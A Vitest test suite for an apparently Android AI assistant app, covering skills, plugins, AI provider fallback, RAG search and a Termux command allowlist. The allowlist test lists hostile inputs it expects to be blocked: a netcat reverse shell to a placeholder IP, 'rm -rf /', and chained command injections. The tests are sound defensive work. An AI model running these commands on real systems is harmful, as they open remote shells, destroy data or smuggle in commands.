import fs from 'node:fs';
import path from 'node:path';
import { beforeEach, describe, expect, it } from 'vitest';
import { SkillRegistry } from '../src/lib/skills/SkillRegistry';
import { SkillLoader } from '../src/lib/skills/SkillLoader';
import { SkillExecutor } from '../src/lib/skills/SkillExecutor';
import { defaultInstalledSkills } from '../src/lib/skills/engine';
import { BUILTIN_PLUGINS, defaultInstalledPlugins } from '../src/lib/plugins';
import { PluginLoader, clearPluginLogs, loadPluginLogs } from '../src/lib/plugins/PluginLoader';
import { PluginRegistry } from '../src/lib/plugins/PluginRegistry';
import { buildChatRequest } from '../src/lib/ai/providers';
import { callExtendedProvider } from '../src/lib/ai/customProviders';
import { buildFallbackChain, isFallbackEligibleError } from '../src/lib/ai/fallback';
import type { HttpTransport } from '../src/lib/ai/transport';
import {
  addDocumentDetailed,
  createEmptyRagStore,
  formatRagCitations,
  searchRag,
  updateDocument,
} from '../src/lib/rag/engine';
import { OPEN_SOURCE_MODELS } from '../src/lib/models/manager';
import { validateTermuxCommand } from '../src/lib/selfUpgrade';
import type { ToolContext } from '../src/lib/tools/types';

function mockToolCtx(): ToolContext {
  return {
    agentEnabled: () => true,
    saveMemory: () => {},
    addStudyCard: () => {},
    device: {
      kind: 'web',
      ensureNotifications: async () => 'granted',
      status: async () => ({ battery: 82, charging: true, online: true, network: 'wifi', sdk: 35, model: 'QA-Device' }),
      setVolume: async () => ({ level: 6, max: 15, percent: 40 }),
      setRinger: async (mode) => ({ ringer: mode }),
      mediaControl: async (action) => ({ action }),
      vibrate: async (ms) => ({ ms }),
      openApp: async (name) => ({ opened: name }),
      openUrl: async (url) => ({ url }),
      addReminder: async (r) => ({ id: 'rem-1', title: r.title, body: r.body ?? '', triggerAt: r.triggerAt }),
      listReminders: async () => [],
      cancelReminder: async () => true,
      cancelAllReminders: async () => 0,
    },
  };
}

describe('Phase 5 — Execute ALL 22 local Skills end-to-end', () => {
  it('loads SKILL.md + metadata.json and executes all 22 skills through SkillExecutor', async () => {
    const idxPath = path.resolve(process.cwd(), 'skills/index.json');
    const idx = JSON.parse(fs.readFileSync(idxPath, 'utf8')) as {
      count: number;
      skills: { name: string; skillPath: string; metadataPath: string; requiresConfirmation: boolean }[];
    };
    expect(idx.count).toBe(22);

    const reg = new SkillRegistry();
    const loader = new SkillLoader(reg);
    const exec = new SkillExecutor(reg, loader);
    const installed = defaultInstalledSkills(1000);
    const ctx = mockToolCtx();

    let passed = 0;
    for (const entry of idx.skills) {
      const md = fs.readFileSync(path.resolve(process.cwd(), entry.skillPath), 'utf8');
      const meta = JSON.parse(fs.readFileSync(path.resolve(process.cwd(), entry.metadataPath), 'utf8')) as {
        name: string;
        fileSha256: string;
        dependencies: string[];
      };
      expect(md.length).toBeGreaterThan(80);
      expect(meta.name).toBe(entry.name);
      expect(meta.fileSha256).toMatch(/^[0-9a-f]{64}$/);
      expect(Array.isArray(meta.dependencies)).toBe(true);

      // Gate check without confirmation
      const unconfirmed = await exec.runByName({
        name: entry.name,
        installed,
        confirmed: false,
        toolCtx: ctx,
        runToolFn: async (toolName) => ({ ok: true, summary: `${toolName} ok` }),
      });
      expect(unconfirmed.ok).toBe(true);
      expect(['executed', 'confirmation-required']).toContain(unconfirmed.status);

      // Full execution with explicit confirmation
      const confirmed = await exec.runByName({
        name: entry.name,
        installed,
        confirmed: true,
        toolCtx: ctx,
        runToolFn: async (toolName) => ({ ok: true, summary: `${toolName} ok` }),
      });
      expect(confirmed.ok).toBe(true);
      expect(confirmed.status).toBe('executed');
      expect((confirmed.instructions ?? '').length).toBeGreaterThan(50);
      passed += 1;
    }
    expect(passed).toBe(22);

    // Unknown skill & permission denial error handling
    const missing = await exec.runByName({ name: 'non-existent-skill', installed });
    expect(missing.status).toBe('not-found');
    expect(missing.ok).toBe(false);
  });
});

describe('Phase 6 — Execute ALL 8 Plugins (every single tool) & ALL 6 AI Providers', () => {
  beforeEach(() => clearPluginLogs());

  it('executes every tool across all 8 Android-safe plugins and records execution logs', async () => {
    const reg = new PluginRegistry();
    const loader = new PluginLoader(reg);
    const installed = defaultInstalledPlugins(1000);
    const fakeTransport: HttpTransport = {
      kind: 'web',
      async request(req) {
        if (req.url.includes('icanhazdadjoke')) {
          return {
            status: 200,
            headers: {},
            body: JSON.stringify({ joke: 'Why did the developer go broke? Because he used up all his cache.' }),
          };
        }
        return {
          status: 200,
          headers: {},
          body: JSON.stringify({ rates: { INR: 84.5 } }),
        };
      },
      async stream() {
        return { status: 200 };
      },
    };

    expect(BUILTIN_PLUGINS).toHaveLength(8);
    // Opt-in network plugins (e.g. currency_reference) stay disabled by default; verify then enable for QA execution.
    expect(installed.currency_reference?.enabled).not.toBe(true);
    const allEnabled = Object.fromEntries(
      BUILTIN_PLUGINS.map((p) => [p.id, { version: p.version, enabled: true, installedAt: 1000 }]),
    );
    let totalToolsRun = 0;
    for (const p of BUILTIN_PLUGINS) {
      expect(loader.compatibilityCheck(p).ok).toBe(true);
      for (const tool of p.tools) {
        const res = await loader.execute({
          pluginId: p.id,
          toolName: tool.name,
          args: tool.sampleArgs,
          installed: allEnabled,
          transport: fakeTransport,
        });
        expect(res.ok, `${p.id}.${tool.name} failed: ${res.output}`).toBe(true);
        expect(res.output.length).toBeGreaterThan(0);
        totalToolsRun += 1;
      }
    }
    expect(totalToolsRun).toBeGreaterThanOrEqual(8);
    expect(loadPluginLogs().length).toBeGreaterThanOrEqual(8);

    // Disabled plugin blocked cleanly
    const disabledRes = await loader.execute({
      pluginId: 'dice_and_coin',
      toolName: 'flip_coin',
      args: {},
      installed: { ...installed, dice_and_coin: { ...installed.dice_and_coin, enabled: false } },
    });
    expect(disabledRes.ok).toBe(false);
  });

  it('validates all 6 AI providers (Gemini, Groq, OpenRouter, OpenAI, DeepSeek, Local) + fallback + errors', async () => {
    // Core 3 request builders (no hardcoded secrets)
    const g = buildChatRequest({ provider: 'gemini', key: 'AIzaMock', model: 'gemini-2.5-flash', messages: [{ role: 'user', text: 'hi' }], stream: false });
    expect(g.url).toContain('generativelanguage.googleapis.com');
    const gr = buildChatRequest({ provider: 'groq', key: 'gsk_mock', model: 'llama-3.3-70b-versatile', messages: [{ role: 'user', text: 'hi' }], stream: false });
    expect(gr.url).toBe('https://api.groq.com/openai/v1/chat/completions');
    const or = buildChatRequest({ provider: 'openrouter', key: 'sk-or-v1-mock', model: 'openrouter/auto', messages: [{ role: 'user', text: 'hi' }], stream: false });
    expect(or.url).toBe('https://openrouter.ai/api/v1/chat/completions');

    // Extended 3 OpenAI-compatible providers (mocked HTTP transport: success + 429 + timeout)
    const okTransport: HttpTransport = {
      kind: 'web',
      async request(req) {
        return { status: 200, headers: {}, body: JSON.stringify({ choices: [{ message: { content: `OK from ${req.url}` } }] }) };
      },
      async stream() { return { status: 200 }; },
    };
    for (const p of ['openai', 'deepseek', 'custom'] as const) {
      const res = await callExtendedProvider({ provider: p, key: p === 'custom' ? '' : 'sk-mock', messages: [{ role: 'user', text: 'ping' }], transport: okTransport });
      expect(res.ok).toBe(true);
      expect(res.text).toContain('OK from');
    }

    const err429Transport: HttpTransport = {
      kind: 'web',
      async request() { return { status: 429, headers: {}, body: '{}' }; },
      async stream() { return { status: 429 }; },
    };
    const rateErr = await callExtendedProvider({ provider: 'openai', key: 'sk-mock', messages: [{ role: 'user', text: 'ping' }], transport: err429Transport });
    expect(rateErr.ok).toBe(false);
    expect(rateErr.status).toBe(429);

    const timeoutTransport: HttpTransport = {
      kind: 'web',
      async request() { throw new Error('Request timed out'); },
      async stream() { return { status: 408 }; },
    };
    const tErr = await callExtendedProvider({ provider: 'deepseek', key: 'sk-mock', messages: [{ role: 'user', text: 'ping' }], transport: timeoutTransport });
    expect(tErr.ok).toBe(false);
    expect(tErr.error).toContain('timed out');

    // Failover chain ordering
    const chain = buildFallbackChain('groq', { gemini: 'AIzaMock', groq: 'gsk_mock', openrouter: 'sk-or-v1-mock' });
    expect(chain.map((c) => c.provider)).toEqual(['groq', 'gemini', 'openrouter']);
    expect(isFallbackEligibleError('rate_limit')).toBe(true);
    expect(isFallbackEligibleError('timeout')).toBe(true);
    expect(isFallbackEligibleError('server')).toBe(true);
    expect(isFallbackEligibleError('network')).toBe(true);
    expect(isFallbackEligibleError('invalid_key')).toBe(false);
  });
});

describe('Phase 7 & 3 — RAG duplicate detection/update, strict Termux allowlist & Model Catalog', () => {
  it('detects duplicate RAG docs, updates docs cleanly, and returns cited search hits', () => {
    let store = createEmptyRagStore();
    const first = addDocumentDetailed(store, { name: 'Physics', text: 'Ohm law states V equals I times R for ohmic conductors.' });
    expect(first.added).toBe(true);
    expect(first.duplicate).toBe(false);
    store = first.store;

    const dup = addDocumentDetailed(store, { name: 'Physics Copy', text: 'Ohm law states  V equals I times R for ohmic conductors.' });
    expect(dup.added).toBe(false);
    expect(dup.duplicate).toBe(true);
    expect(dup.existingDocId).toBe(first.docId);

    const updated = updateDocument(store, first.docId!, { text: 'Updated note: Faraday law governs electromagnetic induction.' });
    const hits = searchRag(updated, 'electromagnetic induction', 3);
    expect(hits.length).toBeGreaterThan(0);
    expect(formatRagCitations(hits)).toContain('[Source: Physics, Page 1]');
  });

  it('enforces strict Termux safe command allowlist and blocks shell injection chains', () => {
    expect(validateTermuxCommand('echo hello world', true).allowed).toBe(true);
    expect(validateTermuxCommand('git status', true).allowed).toBe(true);
    expect(validateTermuxCommand('python3 --version', true).allowed).toBe(true);
    expect(validateTermuxCommand('echo hi; whoami', true).allowed).toBe(false);
    expect(validateTermuxCommand('ls && id', true).allowed).toBe(false);
    expect(validateTermuxCommand('echo $(whoami)', true).allowed).toBe(false);
    expect(validateTermuxCommand('nc -e /bin/sh 1.2.3.4 4444', true).allowed).toBe(false);
    expect(validateTermuxCommand('rm -rf /', false).allowed).toBe(false);
  });

  it('keeps all MIT/Apache-2.0 models SHA-verified with accurate runtime statuses', () => {
    const ready = OPEN_SOURCE_MODELS.filter((m) => m.status === 'ready-native-runtime');
    const downloadable = OPEN_SOURCE_MODELS.filter((m) => m.status === 'downloadable');
    expect(ready.map((m) => m.id)).toEqual(['silero_vad_onnx', 'dtln_aec_stage1', 'dtln_aec_stage2', 'yamnet_laughter', 'blazeface_short_range']);
    expect(ready.every((m) => /^[0-9a-f]{64}$/.test(m.sha256))).toBe(true);
    expect(downloadable.map((m) => m.id)).toEqual([
      'nemo_speakernet_onnx',
      'vosk_small_hi',
      'vosk_small_en_in',
      'piper_hi_priyamvada_int8',
      'piper_hi_pratham_int8',
      'piper_en_lessac_int8',
    ]);
    expect(downloadable.every((m) => /^[0-9a-f]{64}$/.test(m.sha256))).toBe(true);
  });
});
